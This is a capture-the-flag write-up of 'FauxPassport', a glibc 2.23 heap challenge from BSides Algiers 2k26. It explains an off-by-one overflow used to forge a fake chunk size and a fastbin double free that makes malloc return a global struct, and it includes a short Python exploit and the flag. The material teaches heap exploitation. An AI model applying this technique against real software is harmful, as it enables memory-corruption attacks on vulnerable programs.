---
title: "Exploiting an off-by-one | BSides Algiers 2k26 FauxPassport writeup"
summary: "A glibc 2.23 heap challenge. I used a one-byte overflow to build a fake chunk size inside a global variable, made malloc return it through a fastbin double free, and set cleared to 0x1337."
comment: "One byte of overflow is enough to forge a chunk. That's the scary part of old glibc. It had been a while since I traced a fastbin double free by hand."
---

A writeup of "FauxPassport", a pwn challenge from BSides Algiers 2k26 CTF. A one-byte overflow builds a fake chunk, and a fastbin double free allocates it.

> Welcome to the Algerian borders!
> I was about to pass, but the security stopped me: "Not so **FAST**!"

- Connection: `nc pwn-fauxpassport.challenges.bsides.shellmates.club 11405`
- Files: `chall` (x86-64 ELF, no PIE), `main.c`, `libc.so.6`, `ld-linux-x86-64.so.2`
- Tags: pwn, heap, fastbin, off-by-one
- Flag: `shellmates{0ff_by_0n3_s1gn4tur3_f0rg3d_th3_st4mp}`

## First look

- The libc is **glibc 2.23** (`Ubuntu GLIBC 2.23-0ubuntu11.3`). This version has no tcache yet, and the fastbin checks are loose.
- There is no PIE, so global variable addresses are fixed.

```c
char  *bags[MAX_BAGS];        // 0x602140
size_t sizes[MAX_BAGS];       // 0x6020a0

struct {
    char name[8];             // +0x00
    unsigned long stamp;      // +0x08
    char destination[8];      // +0x10
    unsigned long cleared;    // +0x18
} __attribute__((aligned(16))) passport;      // 0x602120
```

There are five menu items.

1. Sign passport (writes to `name`)
2. Show passport
3. Declare bag (`malloc(size)` and write contents; `size` up to 0x70)
4. Drop bag (`free`)
5. Cross border (flag if `passport.cleared == 0x1337`)

There is no way to write `cleared` directly.

## The bugs

### (1) A one-byte overflow (off-by-one)

```c
void sign_passport() {
    printf("Name: ");
    for (int i = 0; i <= 8; i++) {                 // i <= 8, so it loops 9 times
        if (read(0, &passport.name[i], 1) != 1) break;
        if (passport.name[i] == '\n') {
            passport.name[i] = 0;
            break;
        }
    }
```

`name` is 8 bytes, but 9 bytes can be written. The 9th byte is the lowest byte of `stamp`.

### (2) Freed pointers are not cleared

```c
void drop_bag() {
    unsigned long idx = get_idx();
    free(bags[idx]);            // no bags[idx] = NULL
```

The same index can be freed any number of times (double free).

## Approach

If you treat `passport` as a heap chunk, the layout lines up exactly.

| passport | As a chunk |
|---|---|
| `name[8]` | prev_size |
| `stamp` | **size** |
| `destination[8]` | start of the user area (the address `malloc` returns) |
| `cleared` | from byte 8 of the user area |

When glibc 2.23 takes a chunk from a fastbin, it only checks that the size matches that bin. If `stamp` is set to `0x71`, `passport` looks like a chunk that could belong in the 0x70 fastbin. Then if the fastbin link points to `passport`, `malloc` returns the address of `destination`.

The **FAST** in the description and the `aligned(16)` on the struct are the hints.

## Exploitation

1. **Write the fake size.** With menu 1, send `"A"*8 + "\x71"`, exactly 9 bytes, **with no newline**. This makes `stamp = 0x71`. (If the 9th byte is a newline, it gets replaced with 0.)

2. **Create two 0x70 chunks.** Allocate bag 0 and bag 1 with size `0x68` (`malloc(0x68)` gives a 0x70 chunk).

3. **Double free.** `free` in the order 0 → 1 → 0. Freeing the same chunk twice in a row makes glibc detect "same as the fastbin head" and abort, so put another one in between. The fastbin becomes `A → B → A`.

4. **Overwrite the link.** Allocate bag 2 with `0x68` (A comes back). Write `0x602120` (the address of `passport`) into its first 8 bytes. A is still in the fastbin too, so this becomes A's fd (the field pointing to the next chunk). The fastbin is now `B → A → passport`.

5. **Take two out.** Allocate bag 3 and bag 4 with `0x68` (B and A). The head of the fastbin is now `passport`.

6. **Allocate `passport`.** Allocate bag 5 with `0x68`. It passes the size check (`0x71` → the 0x70 bin), and the returned address is `0x602130` = `destination`. Writing `"ALGERIA!"` (8 bytes) + `p64(0x1337)` as the contents gives `cleared = 0x1337`.

7. **Menu 5.** The flag is printed.

```python
menu(1); ru(b"Name: "); s.sendall(b"A"*8 + b"\x71"); ru(b"Signed.\n")
declare(0, b"a"); declare(1, b"b")
drop(0); drop(1); drop(0)
declare(2, struct.pack("<Q", 0x602120))
declare(3, b"c"); declare(4, b"d")
declare(5, b"ALGERIA!" + struct.pack("<Q", 0x1337))
menu(5)
```

No libc leak and no shell are needed. It worked in one connection.

## Output

```
[+] Welcome to Algeria! shellmates{0ff_by_0n3_s1gn4tur3_f0rg3d_th3_st4mp}
```

## Takeaways

- A fastbin double free goes: free A, B, A in that order → allocate and write fd → allocate twice → the next allocation returns any address you want. In glibc 2.23 it works if the target has a plausible size.
- A one-byte overflow looks small on its own, but it can be used to build a fake chunk size.
- Newer glibc (2.26 and later) has tcache, and from 2.32 fd is encrypted (safe-linking), so the same trick does not work as-is. Checking the provided libc version first matters.
- The allocation in step 6 writes `bags[5]` and `sizes[5]`, but those are separate from `passport`, so they have no effect.
